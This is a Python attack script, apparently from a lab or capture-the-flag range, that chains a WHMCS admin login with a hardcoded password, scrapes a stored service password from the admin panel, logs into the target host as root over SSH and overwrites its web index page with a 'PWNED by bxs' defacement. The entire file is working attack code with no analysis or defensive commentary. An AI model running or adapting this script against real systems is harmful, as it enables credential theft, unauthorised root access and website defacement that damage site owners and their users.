#!/usr/bin/env python3
# Windows phase 3+4: WHMCS admin login -> decrypted service password -> ssh -> deface
import http.client, urllib.parse, re, sys, time, os
CLOUD="192.168.100.100"; HOST="192.168.100.123"
ADMIN_USER="admin"; ADMIN_PASS="Pwned123!"
PAGE=("""<html>
<head><meta charset="utf-8"><title>PWNED by bxs</title></head>
<body style="background:#000;color:#0f0;font-family:monospace;text-align:center;padding-top:20vh">
<h1 style="font-size:64px">PWNED by bxs</h1>
<h2 style="font-size:40px">关注BXS喵，关注BXS谢谢喵</h2>
</body></html>
""").encode("utf-8")
class HTTP:
    def __init__(self, host): self.host=host; self.cookies={}
    def _cookie(self, r):
        for k,v in r.getheaders():
            if k.lower()=="set-cookie":
                nv=v.split(";",1)[0]
                if "=" in nv:
                    n,val=nv.split("=",1); self.cookies[n.strip()]=val.strip()
    def get(self, path, timeout=20):
        h=http.client.HTTPConnection(self.host,80,timeout=timeout)
        h.request("GET",path,headers={"Cookie":"; ".join("%s=%s"%kv for kv in self.cookies.items()),"User-Agent":"Mozilla/5.0"})
        r=h.getresponse(); b=r.read(); self._cookie(r); out=(r.status,dict(r.getheaders()),b); h.close(); return out
    def post(self, path, data, timeout=60):
        h=http.client.HTTPConnection(self.host,80,timeout=timeout)
        b=urllib.parse.urlencode(data)
        h.request("POST",path,body=b,headers={"Content-Type":"application/x-www-form-urlencoded","Cookie":"; ".join("%s=%s"%kv for kv in self.cookies.items()),"User-Agent":"Mozilla/5.0"})
        r=h.getresponse(); bb=r.read(); self._cookie(r); out=(r.status,dict(r.getheaders()),bb); h.close(); return out
def admin_login():
    w=HTTP(CLOUD)
    st,hd,body=w.get("/admin/login.php")
    m=re.search(rb'name="token" value="([0-9a-f]+)"',body)
    if not m: print("[-] no token"); return None
    st,hd,body=w.post("/admin/dologin.php",{"token":m.group(1).decode(),"username":ADMIN_USER,"password":ADMIN_PASS,"rememberme":"1","redirect":""})
    loc=hd.get("Location","")
    print("[*] login status",st,"loc",loc)
    if st in (301,302,303) and "incorrect" not in loc:
        st2,hd2,b2=w.get("/admin/index.php")
        if b"Dashboard" in b2: print("[+] admin login OK"); return w
    print("[-] login failed"); return None
def service_password(w):
    st,hd,body=w.get("/admin/clientsservices.php?userid=1")
    m=re.search(rb'name="password" value="([^"]+)"',body)
    return m.group(1).decode() if m else None
def main():
    w=admin_login()
    if not w: return 1
    pw=service_password(w)
    print("[+] host root password:",pw)
    if not pw: return 2
    import paramiko
    c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST,22,"root",pw,timeout=15,look_for_keys=False,allow_agent=False)
    stdin,stdout,stderr=c.exec_command("cat > /var/www/html/index.html; echo __OK__")
    stdin.write(PAGE); stdin.channel.shutdown_write()
    out=stdout.read().decode(errors="replace"); c.close()
    print("[+] ssh write:", "__OK__" in out)
    return 0
if __name__=="__main__": sys.exit(main())
